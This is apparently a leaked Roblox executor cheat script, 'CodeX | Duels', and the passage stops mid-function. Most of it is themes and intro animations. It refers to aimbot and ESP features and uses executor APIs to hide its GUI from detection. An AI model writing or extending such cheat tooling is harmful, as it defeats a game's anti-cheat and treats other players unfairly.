--- leaked by https://discord.gg/nN2v7GbjNu

-- CodeX | Duels
-- Independent visual refresh and branding update.

local Players = game:GetService("Players")
local TweenService = game:GetService("TweenService")
local UIS = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local Lighting = game:GetService("Lighting")
local HS = game:GetService("HttpService")
local player = Players.LocalPlayer

-- Always-on anti-crasher watchdog.  This intentionally keeps the uploaded
-- script's non-invasive protections while avoiding its global tick/spawn
-- replacements and read-only Kick/Teleport overrides, which can break CodeX.
local _CODEX_ANTI_CRASHER_INSTANCE={}
_G.__CODEX_ANTI_CRASHER_INSTANCE=_CODEX_ANTI_CRASHER_INSTANCE
do
    local watchdog=_CODEX_ANTI_CRASHER_INSTANCE

    -- Periodically release collectable Lua memory.  The token also makes an
    -- older watchdog stop automatically when CodeX is executed again.
    task.spawn(function()
        while _G.__CODEX_ANTI_CRASHER_INSTANCE==watchdog do
            task.wait(10)
            pcall(function()
                if collectgarbage("count")>100000 then collectgarbage("collect") end
            end)
        end
    end)

    -- Keep the local character references healthy without mutating Roblox
    -- services or replacing global scheduler/time functions.
    task.spawn(function()
        while _G.__CODEX_ANTI_CRASHER_INSTANCE==watchdog do
            task.wait(1)
            pcall(function()
                local char=player.Character
                if char and not char.Parent then player.Character=nil end
            end)
        end
    end)
end

-- In executors the script can be run more than once.  Keep old
-- CharacterAdded callbacks from rebuilding the overhead banner with their
-- old default-red theme after a respawn.
local _CODEXCC_INSTANCE={}
_G.__CODEXCC_ACTIVE_INSTANCE=_CODEXCC_INSTANCE
pcall(function()
    if _G.__CODEX_MINECRAFT_TEARDOWN then _G.__CODEX_MINECRAFT_TEARDOWN() end
    if _G.__CODEX_ANTIDIE_TEARDOWN then _G.__CODEX_ANTIDIE_TEARDOWN() end
    if _G.__CODEX_ANTIFLING_TEARDOWN then _G.__CODEX_ANTIFLING_TEARDOWN() end
    if _G.__CODEX_GALAXY_TEARDOWN then _G.__CODEX_GALAXY_TEARDOWN() end
    if _G.__CODEX_AIMBOT_TEARDOWN then _G.__CODEX_AIMBOT_TEARDOWN() end
    if _G.__CODEX_BLUE_BALLS_STOP then _G.__CODEX_BLUE_BALLS_STOP() end
    if _G.__CODEX_NOCAM_TEARDOWN then _G.__CODEX_NOCAM_TEARDOWN() end
end)
_G.__CODEX_MINECRAFT_TEARDOWN=nil
_G.__CODEX_ANTIDIE_TEARDOWN=nil
_G.__CODEX_ANTIFLING_TEARDOWN=nil
_G.__CODEX_GALAXY_TEARDOWN=nil
_G.__CODEX_AIMBOT_TEARDOWN=nil
_G.__CODEX_NOCAM_TEARDOWN=nil

-- Clear GUI surfaces from earlier settings-enabled releases before rebuilding.
pcall(function()
    local playerGui=player:FindFirstChild("PlayerGui")
    for _,name in ipairs({"CodeXCCSettingsLayer","CodeXCC","CodeXCCMobileControls"}) do
        local old=playerGui and playerGui:FindFirstChild(name)
        if old then old:Destroy() end
    end
end)

-- Stop a previous executor run before creating a second ESP render loop.
pcall(function()
    if type(_G.__CODEXCC_BOXED_ESP_STOP)=="function" then
        _G.__CODEXCC_BOXED_ESP_STOP()
    end
end)

-- The image-sequence intro uses the supplied local Catbox music asset.
local introSoundEnabled = true
local introSongIndex = 1

local animEnabled = false
local backgroundEnabled = true
local backgroundIndex = 1
local fallingStarsEnabled = true
local BACKGROUND_STAR_OPTIONS={"Default","Stars","Matrix","Grid","Pulse","Snow","Circles","None"}
local backgroundStarsMode="Matrix"
local currentColorTheme = "SILVER"
local tabsLayout = "SIDEBAR"
local noCamCollisionEnabled=false
local noCamCollisionConn=nil
local noCamCollisionParts={}
local guiLocked=false
local guiScaleValue=1.02
local progressBarScaleValue=.83


local function makeTheme(accent)
    return {
        accent=accent,
        accentDark=accent:Lerp(Color3.fromRGB(18,18,24),.42),
        accentBg=accent:Lerp(Color3.fromRGB(12,13,20),.86),
        accentHover=accent:Lerp(Color3.fromRGB(48,50,66),.62),
        accentRowHover=accent:Lerp(Color3.fromRGB(12,13,20),.90),
    }
end

local THEME_DEFS = {
    SILVER=makeTheme(Color3.fromRGB(185,190,200)),
}

-- CodeX background choices.
local BACKGROUND_OPTIONS={
    {name="Background 1",image="rbxassetid://99925032440584"},
    {name="Background 2",image="rbxassetid://122791126146512"},
    {name="Background 3",image="rbxassetid://114902457059566"},
    {name="Background 4",image="rbxassetid://135278478698856"},
    {name="Background 5",image="rbxassetid://129931460897554"},
}
local ADAPT_TINTED_BACKGROUNDS={}



local _GACC = {}
do local _t0=THEME_DEFS[currentColorTheme]
    _GACC.accent=_t0.accent; _GACC.accentDark=_t0.accentDark
    _GACC.accentBg=_t0.accentBg; _GACC.accentHover=_t0.accentHover
    _GACC.accentRowHover=_t0.accentRowHover
end

local _themeExtRefs = {}
local _themeStealPills = {}

local function _gAccentGrad(t)
    local a=_GACC.accent; local d=_GACC.accentDark
    local pulse=math.sin(t*0.25)*0.14
    local aR=math.clamp(math.floor(a.R*255*(1+pulse)),0,255)
    local aG=math.clamp(math.floor(a.G*255*(1+pulse)),0,255)
    local aB=math.clamp(math.floor(a.B*255*(1+pulse)),0,255)
    local dR=math.clamp(math.floor(d.R*255*(0.75+pulse*0.25)),0,255)
    local dG=math.clamp(math.floor(d.G*255*(0.75+pulse*0.25)),0,255)
    local dB=math.clamp(math.floor(d.B*255*(0.75+pulse*0.25)),0,255)
    return ColorSequence.new({
        ColorSequenceKeypoint.new(0,   Color3.fromRGB(dR,dG,dB)),
        ColorSequenceKeypoint.new(0.3, Color3.fromRGB(aR,aG,aB)),
        ColorSequenceKeypoint.new(0.6, Color3.fromRGB(255,255,255)),
        ColorSequenceKeypoint.new(0.82,Color3.fromRGB(aR,aG,aB)),
        ColorSequenceKeypoint.new(1,   Color3.fromRGB(dR,dG,dB))
    })
end

if isfile and isfile("CodeXCC.json") then
    local ok2, d2 = pcall(function() return HS:JSONDecode(readfile("CodeXCC.json")) end)
    if ok2 and type(d2)=="table" then
        if type(d2.animEnabled)=="boolean" then animEnabled=d2.animEnabled end
        if type(d2.introEnabled)=="boolean" then introSoundEnabled=d2.introEnabled end
        if type(d2.introSongIndex)=="number" then introSongIndex=math.max(1,math.floor(d2.introSongIndex)) end
        if type(d2.backgroundIndex)=="number" and BACKGROUND_OPTIONS[d2.backgroundIndex] then
            backgroundIndex=math.floor(d2.backgroundIndex)
        end
        backgroundEnabled=true
        -- Matrix is always active and is no longer configurable.
        fallingStarsEnabled=true
        backgroundStarsMode="Matrix"
        if not BACKGROUND_OPTIONS[backgroundIndex] then
            backgroundIndex=1
        end
    end
end
do
    local _selectedTheme=THEME_DEFS[currentColorTheme]
    if _selectedTheme then
        _GACC.accent=_selectedTheme.accent; _GACC.accentDark=_selectedTheme.accentDark
        _GACC.accentBg=_selectedTheme.accentBg; _GACC.accentHover=_selectedTheme.accentHover
        _GACC.accentRowHover=_selectedTheme.accentRowHover
    end
end
_G.__CODEXCC_THEME_NAME=currentColorTheme


local guiReady = false
-- Retained only as disabled legacy code so the replacement intro below is
-- the sole animation/music path that can run.
if false then
-- Sword-swing image-sequence intro.  The source animation is 50 frames
-- at 30 FPS; it stays on screen for 10 seconds.
-- intro and can be skipped from the top-right corner.
guiReady = false
local INTRO_IMAGES={
    "rbxassetid://90082193310359","rbxassetid://140111217806195",
    "rbxassetid://113259892662011","rbxassetid://131132202280501",
    "rbxassetid://119205939792116","rbxassetid://88418000250691",
    "rbxassetid://120238785712873","rbxassetid://83808651896724",
    "rbxassetid://105345289833569","rbxassetid://94330536346405",
    "rbxassetid://136006381271922","rbxassetid://87906794545741",
    "rbxassetid://112714840439381","rbxassetid://135185412807788",
    "rbxassetid://137259627256626","rbxassetid://120220914912790",
    "rbxassetid://93523282075094","rbxassetid://136732688200255",
    "rbxassetid://138525844130589","rbxassetid://140334678801360",
    "rbxassetid://134105611692204","rbxassetid://89336885265398",
    "rbxassetid://101990250036387","rbxassetid://75637145908292",
    "rbxassetid://116874353510206","rbxassetid://109499593730240",
    "rbxassetid://93246503182802","rbxassetid://72860360932966",
    "rbxassetid://99337238315017","rbxassetid://97845911184347",
    "rbxassetid://131590118496375","rbxassetid://94049526088192",
    "rbxassetid://129600097997101","rbxassetid://93840405668970",
    "rbxassetid://102532764909158","rbxassetid://124718361223677",
    "rbxassetid://140151979212906","rbxassetid://77069622782367",
    "rbxassetid://94639382197235","rbxassetid://98828480242667",
    "rbxassetid://135083086902172","rbxassetid://109318742417115",
    "rbxassetid://117259790998663","rbxassetid://124917742187190",
    "rbxassetid://111964888652172","rbxassetid://117782207065349",
    "rbxassetid://72406282546539","rbxassetid://124069160042945",
    "rbxassetid://137758638233258","rbxassetid://98296136420850",
}
local INTRO_DURATION=10
local INTRO_TEXT_COLOR=Color3.fromRGB(175,178,188)
local INTRO_MUSIC_URL="https://files.catbox.moe/siru6c.mp3"
local INTRO_MUSIC_FILE="CodeXCCIntroMusic_siru6c.mp3"
task.spawn(function()
    local contentProvider=game:GetService("ContentProvider")
    pcall(function() contentProvider:PreloadAsync(INTRO_IMAGES) end)
    local introGui=Instance.new("ScreenGui")
    introGui.Name="CodeXCCIntroAnimation"
    introGui.ResetOnSpawn=false
    introGui.IgnoreGuiInset=true
    introGui.DisplayOrder=9999
    introGui.ZIndexBehavior=Enum.ZIndexBehavior.Sibling
    pcall(function() if syn and syn.protect_gui then syn.protect_gui(introGui) end end)
    if not pcall(function() introGui.Parent=game:GetService("CoreGui") end) then
        introGui.Parent=player:WaitForChild("PlayerGui")
    end

    local frame=Instance.new("Frame",introGui)
    frame.Size=UDim2.fromScale(1,1)
    frame.BackgroundColor3=Color3.new(0,0,0)
    frame.BorderSizePixel=0
    frame.ClipsDescendants=true

    local layer1=Instance.new("ImageLabel",frame)
    layer1.Size=UDim2.fromScale(1,1); layer1.BackgroundTransparency=1
    layer1.ScaleType=Enum.ScaleType.Fit; layer1.ZIndex=2
    local layer2=Instance.new("ImageLabel",frame)
    layer2.Size=UDim2.fromScale(1,1); layer2.BackgroundTransparency=1
    layer2.ScaleType=Enum.ScaleType.Fit; layer2.ZIndex=1
    layer1.Image=INTRO_IMAGES[1]; layer2.Image=INTRO_IMAGES[1]

    local title=Instance.new("TextLabel",frame)
    title.AnchorPoint=Vector2.new(.5,.5); title.Position=UDim2.fromScale(.5,.5)
    title.Size=UDim2.new(1,-32,0,150); title.BackgroundTransparency=1
    title.Text="CodeX | Duels"; title.TextColor3=INTRO_TEXT_COLOR
    title.TextStrokeColor3=Color3.new(0,0,0); title.TextStrokeTransparency=1
    title.TextTransparency=1; title.Font=Enum.Font.GothamBlack; title.TextSize=72
    title.TextScaled=true; title.TextWrapped=false
    title.ZIndex=5

    local titleShadow=Instance.new("TextLabel",frame)
    titleShadow.AnchorPoint=Vector2.new(.5,.5); titleShadow.Position=UDim2.new(.5,0,.5,7)
    titleShadow.Size=UDim2.new(1,-32,0,150); titleShadow.BackgroundTransparency=1
    titleShadow.Text="CodeX | Duels"; titleShadow.TextColor3=Color3.new(0,0,0)
    titleShadow.TextStrokeTransparency=1; titleShadow.TextTransparency=1
    titleShadow.Font=Enum.Font.GothamBlack; titleShadow.TextSize=72
    titleShadow.TextScaled=true; titleShadow.TextWrapped=false; titleShadow.ZIndex=4

    local discord=Instance.new("TextLabel",frame)
    discord.AnchorPoint=Vector2.new(.5,.5); discord.Position=UDim2.fromScale(.5,.60)
    discord.Size=UDim2.new(1,-40,0,56); discord.BackgroundTransparency=1
    discord.Text="Discord.gg/CodeXDuels"; discord.TextColor3=INTRO_TEXT_COLOR
    discord.TextStrokeColor3=Color3.new(0,0,0); discord.TextStrokeTransparency=1
    discord.TextTransparency=1; discord.Font=Enum.Font.GothamBold; discord.TextSize=30
    discord.TextScaled=true; discord.TextWrapped=false; discord.ZIndex=5

    local skip=Instance.new("TextButton",frame)
    skip.AnchorPoint=Vector2.new(1,0); skip.Position=UDim2.new(1,-22,0,18)
    skip.Size=UDim2.fromOffset(148,36); skip.BackgroundColor3=Color3.fromRGB(20,20,24)
    skip.BackgroundTransparency=0; skip.BorderSizePixel=0
    skip.Text="SKIP INTRO  →"; skip.TextColor3=INTRO_TEXT_COLOR
    skip.Font=Enum.Font.GothamBlack; skip.TextSize=11; skip.AutoButtonColor=false
    skip.TextStrokeTransparency=1
    skip.ZIndex=6; Instance.new("UICorner",skip).CornerRadius=UDim.new(0,8)
    local skipStroke=Instance.new("UIStroke",skip)
    skipStroke.Color=Color3.fromRGB(92,94,104); skipStroke.Thickness=1.4; skipStroke.Transparency=.08
    skip.MouseEnter:Connect(function()
        TweenService:Create(skip,TweenInfo.new(.16),{BackgroundColor3=Color3.fromRGB(34,35,42),BackgroundTransparency=0}):Play()
        TweenService:Create(skipStroke,TweenInfo.new(.16),{Color=INTRO_TEXT_COLOR,Transparency=0}):Play()
    end)
    skip.MouseLeave:Connect(function()
        TweenService:Create(skip,TweenInfo.new(.2),{BackgroundColor3=Color3.fromRGB(20,20,24),BackgroundTransparency=0}):Play()
        TweenService:Create(skipStroke,TweenInfo.new(.2),{Color=Color3.fromRGB(92,94,104),Transparency=.08}):Play()
    end)

    local skipped=false
    local introFinished=false
    local introSound=nil
    local function stopIntroSound()
        introFinished=true
        if introSound then
            pcall(function() introSound:Stop() end)
            pcall(function() introSound:Destroy() end)
            introSound=nil
        end
    end
    skip.MouseButton1Click:Connect(function()
        skipped=true
        stopIntroSound()
        pcall(function() introGui:Destroy() end)
    end)

    -- Load the supplied Catbox MP3 into the executor's local asset cache.
    -- Roblox SoundId cannot use an HTTPS URL directly, so resolve it through
    -- the custom-asset APIs supported by common executors.
    task.spawn(function()
        pcall(function()
            local function resolveSoundAsset(fileName)
                local loaders={getcustomasset,getsynasset,getasset}
                for _,loader in ipairs(loaders) do
                    if type(loader)=="function" then
                        local ok,result=pcall(function() return loader(fileName) end)
                        if ok and type(result)=="string" and result~="" then return result end
                    end
                end
                return ""
            end
            local soundId=""
            if type(isfile)=="function" and isfile(INTRO_MUSIC_FILE) then
                soundId=resolveSoundAsset(INTRO_MUSIC_FILE)
            end
            if soundId=="" then
                local audioData=nil
                if ok and type(result)=="string" and #result>100 then audioData=result end
                if not audioData then
                    local requestFn=nil
                    if type(http)=="table" and type(http.request)=="function" then
                        requestFn=http.request
                    elseif type(request)=="function" then
                        requestFn=request
                    end
                    if type(requestFn)=="function" then
                        local response=requestFn({Url=INTRO_MUSIC_URL,Method="GET"})
                        if response and type(response.Body)=="string" and #response.Body>100 then
                            audioData=response.Body
                        end
                    end
                end
                if not audioData or type(writefile)~="function" then return end
                writefile(INTRO_MUSIC_FILE,audioData)
                soundId=resolveSoundAsset(INTRO_MUSIC_FILE)
            end
            if soundId=="" or introFinished or skipped or not introGui.Parent then return end
            local soundService=game:GetService("SoundService")
            local oldSound=soundService:FindFirstChild("CodeXCCIntroMusic")
            if oldSound then
                pcall(function() oldSound:Stop() end)
                pcall(function() oldSound:Destroy() end)
            end
            local sound=Instance.new("Sound")
            sound.Name="CodeXCCIntroMusic"
            sound.SoundId=soundId
            sound.Volume=1
            sound.Looped=false
            sound.Parent=soundService
            introSound=sound
            local introSoundStarted=false
            local function playIntroSound()
                if introSoundStarted or introFinished or skipped or not sound.Parent then return end
                introSoundStarted=true
                pcall(function()
                    sound.TimePosition=0
                    sound:Play()
                end)
            end
            if sound.IsLoaded then
                playIntroSound()
            else
                sound.Loaded:Connect(playIntroSound)
                task.delay(.35,playIntroSound)
            end
        end)
    end)

    local currentIdx=1
    local total=#INTRO_IMAGES
    local frameDelay=1/30
    local started=tick()
    local nextFrame=started
    local titleShown=false
    local floatUp=true
    task.spawn(function()
        while introGui.Parent and not skipped do
            local yOffset=floatUp and -7 or 7
            local titleY=floatUp and .5 or .5
            local info=TweenInfo.new(1.35,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut)
            TweenService:Create(title,info,{Position=UDim2.new(.5,0,titleY,yOffset)}):Play()
            TweenService:Create(titleShadow,info,{Position=UDim2.new(.5,0,titleY,yOffset+7)}):Play()
            TweenService:Create(discord,info,{Position=UDim2.new(.5,0,.60,yOffset*.45)}):Play()
            floatUp=not floatUp
            task.wait(1.35)
        end
    end)
    while introGui.Parent and not skipped and tick()-started<INTRO_DURATION do
        local now=tick()
        if not titleShown and now-started>=1.5 then
            titleShown=true
            TweenService:Create(title,TweenInfo.new(.4,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{
                TextTransparency=0,TextStrokeTransparency=.25
            }):Play()
            TweenService:Create(titleShadow,TweenInfo.new(.4,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{
                TextTransparency=.58
            }):Play()
            TweenService:Create(discord,TweenInfo.new(.4,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{
                TextTransparency=.08,TextStrokeTransparency=.35
            }):Play()
        end
        if now>=nextFrame then
            local nextIdx=currentIdx+1
            if nextIdx>total then
                nextIdx=1
            end
            local behind,front
            if layer1.ZIndex==1 then behind=layer1;front=layer2 else behind=layer2;front=layer1 end
            behind.Image=INTRO_IMAGES[nextIdx]
            behind.ZIndex=2; front.ZIndex=1
            currentIdx=nextIdx
            nextFrame=nextFrame+frameDelay
            if nextFrame<now then nextFrame=now+frameDelay end
        end
        RunService.RenderStepped:Wait()
    end
    stopIntroSound()
    if not skipped and introGui.Parent then
        task.wait(.08)
        pcall(function() introGui:Destroy() end)
    end
end)

if false then
    task.spawn(function()
        
        task.wait(1.7)

        
        local shaking = true
        local shakeConn = RunService.RenderStepped:Connect(function()
            if not shaking then return end
            local cam = workspace.CurrentCamera
            if cam then
                local ox = (math.random() * 2 - 1) * 1.8
                local oy = (math.random() * 2 - 1) * 1.8
                cam.CFrame = cam.CFrame * CFrame.new(ox, oy, 0)
            end
        end)
        task.wait(1.6)

        
        shaking = false
        shakeConn:Disconnect()

        
        local introGui = Instance.new("ScreenGui")
        introGui.Name = "CodeXCCIntroTitle"
        introGui.ResetOnSpawn = false
        introGui.IgnoreGuiInset = true
        introGui.DisplayOrder = 9999
        pcall(function() if syn and syn.protect_gui then syn.protect_gui(introGui) end end)
        if not pcall(function() introGui.Parent = game:GetService("CoreGui") end) then
            introGui.Parent = player:WaitForChild("PlayerGui")
        end

        local pokerLbl = Instance.new("TextLabel")
        pokerLbl.Size = UDim2.new(0.8, 0, 0, 130)
        pokerLbl.AnchorPoint = Vector2.new(0.5, 0.5)
        pokerLbl.Position = UDim2.new(0.5, 0, 0.5, 0)
        pokerLbl.BackgroundTransparency = 1
        pokerLbl.RichText = true
        pokerLbl.Text = "CodeX | Duels"
        pokerLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
        pokerLbl.TextScaled = true
        pokerLbl.Font = Enum.Font.GothamBlack
        pokerLbl.TextTransparency = 1
        pokerLbl.TextStrokeTransparency = 1
        pokerLbl.ZIndex = 10
        pokerLbl.Parent = introGui

        
        for i = 1, 25 do
            pokerLbl.TextTransparency = 1 - (i / 25)
            pokerLbl.TextStrokeTransparency = 1 - (i / 25)
            task.wait(0.016)
        end
        pokerLbl.TextTransparency = 0
        pokerLbl.TextStrokeTransparency = 0

        
        task.wait(2.5)

        
        for i = 1, 30 do
            local a = i / 30
            pokerLbl.TextTransparency = a
            pokerLbl.TextStrokeTransparency = a
            task.wait(0.03)
        end

        pokerLbl.TextTransparency = 1
        task.wait(0.05)
        pcall(function() introGui:Destroy() end)
        pcall(function() introGui.Parent = nil end)
    end)
end

if false then
    task.spawn(function()
        local introStarted=tick()
        task.wait(.35)
        local introGui=Instance.new("ScreenGui")
        introGui.Name="CodeXCCIntro"; introGui.ResetOnSpawn=false; introGui.IgnoreGuiInset=true
        introGui.DisplayOrder=9999; introGui.ZIndexBehavior=Enum.ZIndexBehavior.Sibling
        pcall(function() if syn and syn.protect_gui then syn.protect_gui(introGui) end end)
        if not pcall(function() introGui.Parent=game:GetService("CoreGui") end) then introGui.Parent=player:WaitForChild("PlayerGui") end
        local stage=Instance.new("Frame",introGui); stage.Size=UDim2.fromScale(1,1); stage.BackgroundTransparency=1; stage.ClipsDescendants=true
        local function waitForIntroSecond(second)
            local remaining=second-(tick()-introStarted)
            if remaining>0 then task.wait(remaining) end
        end
        local layouts={
            [1]={{.5,.5}},
            [2]={{.28,.28},{.72,.72}},
            [3]={{.27,.27},{.5,.5},{.73,.73}},
            [4]={{.28,.28},{.72,.28},{.28,.72},{.72,.72}},
            [5]={{.27,.27},{.73,.27},{.5,.5},{.27,.73},{.73,.73}},
            [6]={{.28,.23},{.72,.23},{.28,.5},{.72,.5},{.28,.77},{.72,.77}},
        }
        local function makeIntroMark(size,pos,_)
            local group=Instance.new("CanvasGroup",stage)
            group.AnchorPoint=Vector2.new(.5,.5); group.Position=pos; group.Size=UDim2.fromOffset(size+24,size+24); group.BackgroundTransparency=1; group.ZIndex=20

            local shadow=Instance.new("Frame",group)
            shadow.Size=UDim2.fromOffset(size,size); shadow.Position=UDim2.fromOffset(12,14)
            shadow.BackgroundColor3=Color3.fromRGB(0,0,0); shadow.BackgroundTransparency=.38; shadow.BorderSizePixel=0
            shadow.Rotation=45; Instance.new("UICorner",shadow).CornerRadius=UDim.new(0,math.floor(size*.18))

            local mark=Instance.new("Frame",group)
            mark.Size=UDim2.fromOffset(size,size); mark.Position=UDim2.fromOffset(8,7)
            mark.BackgroundColor3=Color3.fromRGB(12,14,24); mark.BorderSizePixel=0; mark.Rotation=45; mark.ZIndex=22
            Instance.new("UICorner",mark).CornerRadius=UDim.new(0,math.floor(size*.18))

            local stroke=Instance.new("UIStroke",mark); stroke.Color=_GACC.accent; stroke.Thickness=2.4
            local grad=Instance.new("UIGradient",mark)
            grad.Color=ColorSequence.new({
                ColorSequenceKeypoint.new(0,Color3.fromRGB(8,10,18)),
                ColorSequenceKeypoint.new(.5,Color3.fromRGB(36,40,66)),
                ColorSequenceKeypoint.new(1,Color3.fromRGB(8,10,18))
            })
            grad.Rotation=35

            local v=Instance.new("TextLabel",mark)
            v.Size=UDim2.fromScale(1,1); v.BackgroundTransparency=1; v.Rotation=-45
            v.Text=""; v.TextColor3=_GACC.accent; v.Font=Enum.Font.GothamBlack
            v.TextScaled=true; v.TextStrokeColor3=Color3.fromRGB(0,0,0); v.TextStrokeTransparency=.35; v.ZIndex=23

            local two=Instance.new("TextLabel",mark)
            two.Size=UDim2.fromScale(.34,.34); two.Position=UDim2.fromScale(.66,.61); two.BackgroundTransparency=1; two.Rotation=-45
            two.Text="2"; two.TextColor3=Color3.fromRGB(245,247,255); two.Font=Enum.Font.GothamBlack
            two.TextScaled=true; two.ZIndex=24

            local shine=Instance.new("Frame",mark)
            shine.Size=UDim2.new(.72,0,.035,0); shine.Position=UDim2.new(.14,0,.16,0)
            shine.BackgroundColor3=Color3.fromRGB(255,255,255); shine.BackgroundTransparency=.3; shine.BorderSizePixel=0
            shine.Rotation=-45; shine.ZIndex=24; Instance.new("UICorner",shine).CornerRadius=UDim.new(1,0)

            local scale=Instance.new("UIScale",group)
            return group,scale,grad
        end
        local marks={}
        local routes={
            {44,UDim2.new(-.1,0,.24,0),UDim2.new(.27,0,.33,0),1,900,.00},
            {54,UDim2.new(-.12,0,.65,0),UDim2.new(.31,0,.62,0),4,1080,.08},
            {38,UDim2.new(.22,0,-.12,0),UDim2.new(.40,0,.27,0),2,-900,.16},
            {46,UDim2.new(.38,0,1.12,0),UDim2.new(.42,0,.72,0),5,1080,.12},
            {44,UDim2.new(1.1,0,.25,0),UDim2.new(.73,0,.34,0),3,-900,.00},
            {54,UDim2.new(1.12,0,.68,0),UDim2.new(.69,0,.63,0),6,-1080,.08},
            {38,UDim2.new(.78,0,-.12,0),UDim2.new(.60,0,.27,0),4,900,.16},
            {46,UDim2.new(.64,0,1.12,0),UDim2.new(.58,0,.72,0),2,-1080,.12},
        }
        for _,route in ipairs(routes) do
            local mark,scale,grad=makeIntroMark(route[1],route[2],route[4]); scale.Scale=.35; mark.GroupTransparency=.18
            table.insert(marks,{mark,scale,grad,route[3],route[5],route[2]})
            task.delay(route[6],function()
                TweenService:Create(mark,TweenInfo.new(.78,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Position=route[3],Rotation=route[5],GroupTransparency=0}):Play()
                TweenService:Create(scale,TweenInfo.new(.7,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1}):Play()
                TweenService:Create(grad,TweenInfo.new(.78),{Rotation=route[5]>0 and 395 or -325,Offset=Vector2.new(route[5]>0 and .28 or -.28,0)}):Play()
            end)
        end
        task.wait(.88)
        for i,item in ipairs(marks) do
            local drift=i%2==0 and 32 or -32
            TweenService:Create(item[1],TweenInfo.new(.48,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{Rotation=item[1].Rotation+drift}):Play()
        end
        waitForIntroSecond(4.4)
        for _,item in ipairs(marks) do
            local direction=item[5]>0 and 1 or -1
            local retreat=item[4]:Lerp(item[6],.42)
            TweenService:Create(item[1],TweenInfo.new(.46,Enum.EasingStyle.Quint,Enum.EasingDirection.InOut),{Position=retreat,Rotation=item[1].Rotation+direction*360}):Play()
            TweenService:Create(item[2],TweenInfo.new(.46,Enum.EasingStyle.Sine,Enum.EasingDirection.InOut),{Scale=.82}):Play()
            TweenService:Create(item[3],TweenInfo.new(.46),{Offset=Vector2.new(-direction*.2,0),Rotation=direction*210}):Play()
        end
        waitForIntroSecond(5.0)
        for _,item in ipairs(marks) do
            local direction=item[5]>0 and 1 or -1
            TweenService:Create(item[1],TweenInfo.new(.58,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Position=item[4],Rotation=item[1].Rotation+direction*720}):Play()
            TweenService:Create(item[2],TweenInfo.new(.5,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1}):Play()
            TweenService:Create(item[3],TweenInfo.new(.58),{Offset=Vector2.new(direction*.3,0),Rotation=direction*395}):Play()
        end
        local center,centerScale,centerGrad=makeIntroMark(98,UDim2.new(.5,0,1.18,0),6); centerScale.Scale=.56; center.GroupTransparency=.08; center.ZIndex=40
        TweenService:Create(center,TweenInfo.new(.82,Enum.EasingStyle.Bounce,Enum.EasingDirection.Out),{Position=UDim2.new(.5,0,.5,0),Rotation=1440,GroupTransparency=0}):Play()
        TweenService:Create(centerScale,TweenInfo.new(.66,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1}):Play(); TweenService:Create(centerGrad,TweenInfo.new(.82),{Rotation=430,Offset=Vector2.new(.42,0)}):Play()
        task.wait(.76)
        local impact=Instance.new("Frame",stage); impact.AnchorPoint=Vector2.new(.5,.5); impact.Position=UDim2.fromScale(.5,.5); impact.Size=UDim2.fromOffset(80,80); impact.BackgroundTransparency=1; impact.ZIndex=15
        Instance.new("UICorner",impact).CornerRadius=UDim.new(1,0); local impactStroke=Instance.new("UIStroke",impact); impactStroke.Color=_GACC.accent; impactStroke.Thickness=3; impactStroke.Transparency=.05
        TweenService:Create(impact,TweenInfo.new(.52,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Size=UDim2.fromOffset(310,310)}):Play(); TweenService:Create(impactStroke,TweenInfo.new(.52),{Transparency=1,Thickness=1}):Play()
        for i=1,12 do
            local spark=Instance.new("Frame",stage); spark.AnchorPoint=Vector2.new(.5,.5); spark.Position=UDim2.fromScale(.5,.5); spark.Size=UDim2.fromOffset(i%3==0 and 6 or 3,i%3==0 and 18 or 12)
            spark.BackgroundColor3=i%2==0 and _GACC.accent or Color3.fromRGB(245,247,255); spark.BorderSizePixel=0; spark.ZIndex=16; spark.Rotation=i*30; Instance.new("UICorner",spark).CornerRadius=UDim.new(1,0)
            local angle=math.rad(i*30); local radius=115+(i%3)*18
            TweenService:Create(spark,TweenInfo.new(.48,Enum.EasingStyle.Quint,Enum.EasingDirection.Out),{Position=UDim2.new(.5,math.cos(angle)*radius,.5,math.sin(angle)*radius),BackgroundTransparency=1,Rotation=i*30+90}):Play()
        end
        TweenService:Create(centerScale,TweenInfo.new(.12,Enum.EasingStyle.Quad,Enum.EasingDirection.Out),{Scale=.88}):Play(); task.wait(.12); TweenService:Create(centerScale,TweenInfo.new(.24,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Scale=1}):Play()
        task.wait(.55); for _,item in ipairs(marks) do TweenService:Create(item[1],TweenInfo.new(.38,Enum.EasingStyle.Quint,Enum.EasingDirection.In),{Position=UDim2.fromScale(.5,.5),Rotation=item[1].Rotation+180,GroupTransparency=1}):Play(); TweenService:Create(item[2],TweenInfo.new(.38),{Scale=.3}):Play() end
        TweenService:Create(center,TweenInfo.new(.34,Enum.EasingStyle.Back,Enum.EasingDirection.In),{Position=UDim2.new(.5,0,.45,0),Rotation=1530,GroupTransparency=1}):Play(); TweenService:Create(centerScale,TweenInfo.new(.34),{Scale=.55}):Play()
        task.wait(.25)
        local title=Instance.new("TextLabel",stage); title.AnchorPoint=Vector2.new(.5,.5); title.Position=UDim2.new(.5,0,.62,0); title.Size=UDim2.new(0,420,0,80)
        title.BackgroundTransparency=1; title.RichText=true; title.Text="CodeX | Duels"; title.TextColor3=Color3.fromRGB(245,247,255); title.TextSize=46; title.Font=Enum.Font.GothamBlack
        title.TextTransparency=1; title.TextStrokeColor3=Color3.fromRGB(10,10,16); title.TextStrokeTransparency=1; title.ZIndex=30
        TweenService:Create(title,TweenInfo.new(.52,Enum.EasingStyle.Back,Enum.EasingDirection.Out),{Position=UDim2.new(.5,0,.5,0),TextTransparency=0,TextStrokeTransparency=.3}):Play()
        local underline=Instance.new("Frame",stage); underline.AnchorPoint=Vector2.new(.5,.5); underline.Position=UDim2.new(.5,0,.555,0); underline.Size=UDim2.fromOffset(0,2); underline.BackgroundColor3=_GACC.accent; underline.BorderSizePixel=0; underline.ZIndex=30; Instance.new("UICorner",underline).CornerRadius=UDim.new(1,0)
